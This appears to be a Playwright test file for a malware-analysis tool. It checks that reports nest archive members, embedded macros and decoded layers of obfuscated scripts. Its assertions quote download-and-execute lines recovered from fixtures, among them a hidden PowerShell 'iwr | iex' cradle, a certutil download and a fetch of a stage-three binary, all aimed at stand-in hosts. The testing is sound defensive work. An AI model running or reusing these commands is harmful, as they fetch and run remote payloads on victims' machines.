// ════════════════════════════════════════════════════════════════════════════
// report.spec.ts — the report (src/report-model.js) carries what is inside a
// file, down to the thing that matters.
//
// The contents scan keeps a report node for every file it analyses, so a
// container's report reaches the members' own verdicts, rule hits,
// indicators and bodies: the macro document in a ZIP attached to an email,
// the file an OLE package carries, the script a JAR bundles, the layers a
// payload was decoded through. `corpus.spec.ts` checks every fixture's
// report against the schema; this spec checks the shapes that matter.
// ════════════════════════════════════════════════════════════════════════════

import { test, expect } from '@playwright/test';
import { useSharedBundlePage, loadFixture, dumpFindings, dumpReport, reportProblems, reportNodes, Report } from '../helpers/playwright-helpers';

const ctx = useSharedBundlePage();

async function open(rel: string): Promise<Report> {
  await loadFixture(ctx.page, rel);
  const report = await dumpReport(ctx.page);
  expect(report).not.toBeNull();
  expect(await reportProblems(ctx.page, report!)).toEqual([]);
  return report!;
}

test('email → ZIP attachment → macro document → its macro', async () => {
  const r = await open('examples/email/invoice-zip-attachment.eml');
  const n = reportNodes(r);
  expect([...n.keys()]).toEqual([
    '/', '/INV-2291.zip', '/INV-2291.zip/INV-2291.docm',
    '/INV-2291.zip/INV-2291.docm/@macro:ThisDocument', '/INV-2291.zip/README.txt',
  ]);
  expect(r.root.severity).toBe('critical');
  expect(r.root.verdict!.drivers[0].node).toBe('/INV-2291.zip');

  const docm = n.get('/INV-2291.zip/INV-2291.docm')!;
  expect(docm.analysis.status).toBe('analysed');
  expect(docm.severity).toBe('critical');
  expect(docm.format!.id).toBe('docx');
  expect(docm.hashes!.sha256).toMatch(/^[0-9a-f]{64}$/);
  const rules = docm.detections.map(d => d.rule).filter(Boolean);
  expect(rules).toContain('VBA_Download_Capability');
  expect(docm.indicators.map(i => i.value)).toContain('https://example.com/loader.dotm');

  const mod = n.get('/INV-2291.zip/INV-2291.docm/@macro:ThisDocument')!;
  expect(mod.kind).toBe('macro');
  expect(r.bodies[mod.bodies[0].id]).toContain('Sub AutoOpen()');

  // The node and the scan's row agree; the ZIP row's reason names the docm.
  const f = await dumpFindings(ctx.page);
  expect(f.inner!.items[0].tier).toBe(n.get('/INV-2291.zip')!.severity);
  expect(n.get('/INV-2291.zip')!.verdict!.drivers[0].node).toBe('/INV-2291.zip/INV-2291.docm');
});

test('decoded layers nest under the layer they were decoded from', async () => {
  const r = await open('examples/encoded-payloads/nested-triple-b64-url.txt');
  const n = reportNodes(r);
  const deepest = n.get('/@decoded:1/@decoded:1/@decoded:1')!;
  expect(deepest.kind).toBe('decoded');
  expect(deepest.label).toBe('Decoded Base64 → Base64 → Base64 → text');
  expect(r.bodies[deepest.bodies[0].id]).toBe('http://malware.example.org/stage3/dropper.exe');
  expect(deepest.indicators.map(i => i.value)).toContain('http://malware.example.org/stage3/dropper.exe');
  // The opened file lists the URL too, and says which layer it came from.
  const url = r.root.indicators.find(i => i.value === 'http://malware.example.org/stage3/dropper.exe')!;
  expect(url.from).toBe('/@decoded:1');
});

test('a PDF attachment, an OLE package and a JAR resource are members', async () => {
  let n = reportNodes(await open('examples/pdf/attachment-dropper.pdf'));
  const vbs = n.get('/invoice.vbs')!;
  expect(vbs.severity).toBe('critical');
  expect(vbs.bodies.map(b => b.key)).toEqual(['text']);

  n = reportNodes(await open('examples/office/packaged-docm.rtf'));
  expect(n.get('/@object:1')!.name).toBe('Package');
  expect(n.get('/@object:1/invoice.docm')!.severity).toBe('critical');
  expect(n.get('/@object:1/invoice.docm/@macro:ThisDocument')!.bodies[0].kept).toBeGreaterThan(0);

  const r = await open('examples/java/bundled-script.jar');
  n = reportNodes(r);
  const ps1 = n.get('/scripts%2Finstall.ps1')!;
  expect(ps1.path).toBe('scripts/install.ps1');
  expect(ps1.severity).toBe('critical');
  expect(r.bodies[ps1.id + '#text']).toContain('Write-Host "[TEST] String concatenation obfuscation:"');
  expect(ps1.children.some(c => c.kind === 'decoded')).toBe(true);
});

test('Export → Copy report as JSON copies the report', async () => {
  await loadFixture(ctx.page, 'examples/email/invoice-zip-attachment.eml');
  const copied = await ctx.page.evaluate(async () => {
    const app = (window as any).app;
    let text = '';
    const real = app._copyToClipboard;
    app._copyToClipboard = (t: string) => { text = t; };
    try {
      (document.getElementById('btn-export') as HTMLElement).click();
      (document.querySelector('[data-export-id="report-json"]') as HTMLElement).click();
    } finally {
      app._copyToClipboard = real;
    }
    return text;
  });
  const fromMenu = JSON.parse(copied);
  expect(fromMenu.schema).toBe('loupe-report');
  expect(fromMenu).toEqual(await dumpReport(ctx.page));
});

// VBScript / VBA / JScript deobfuscation (src/decoders/vbs-obfuscation.js,
// jscript-obfuscation.js): the readable script and its layers are report
// nodes, from a macro, from a script inside a ZIP, from a Script Encoder file.
test('obfuscated scripts come back as decoded layers: a macro, a .vbs in a ZIP, a .vbe onion, JScript', async () => {
  const bodyOf = (r: Report, node: { bodies: Array<{ id: string }> }) => r.bodies[node.bodies[0].id] || '';
  const decoded = (r: Report, re: RegExp) => [...reportNodes(r).values()].filter(x => x.kind === 'decoded' && re.test(x.label));

  let r = await open('examples/office/obfuscated-macro.docm');
  let d = decoded(r, /VBScript deobfuscation/);
  expect(d.length).toBe(1);
  expect(bodyOf(r, d[0])).toContain('c = "powershell -nop -w hidden -c iwr https://macro.example.invalid/update.ps1 | iex"');
  expect(d[0].facts.map(f => f.key)).toContain('decoded');
  expect(r.root.indicators.some(i => i.value === 'https://macro.example.invalid/update.ps1')).toBe(true);
  expect(['high', 'critical']).toContain(r.root.severity);

  r = await open('examples/archives/vbs-dropper.zip');
  d = decoded(r, /VBScript ExecuteGlobal/);
  expect(d.length).toBe(1);
  expect(d[0].id.startsWith('/Invoice_2024-0117.vbs/@decoded:')).toBe(true);
  expect(bodyOf(r, d[0])).toContain('certutil -urlcache -split -f http://zip.example.invalid/a.exe');

  r = await open('examples/windows-scripts/execute-onion.vbe');
  d = decoded(r, /VBScript Execute/);
  const deepest = d.sort((a, b) => b.id.length - a.id.length)[0];
  expect(deepest.id.split('/@decoded:').length - 1).toBeGreaterThanOrEqual(4);
  expect(bodyOf(r, deepest)).toContain('x.Open "GET", "http://198.51.100.23/stage3.bin", False');

  r = await open('examples/windows-scripts/wsh-dropper.js');
  d = decoded(r, /JScript eval/);
  expect(d.length).toBe(1);
  expect(bodyOf(r, d[0])).toContain("new ActiveXObject('WScript.Shell')");
  expect(r.root.indicators.some(i => i.value === 'https://jscript.example.invalid/p.ps1')).toBe(true);
});
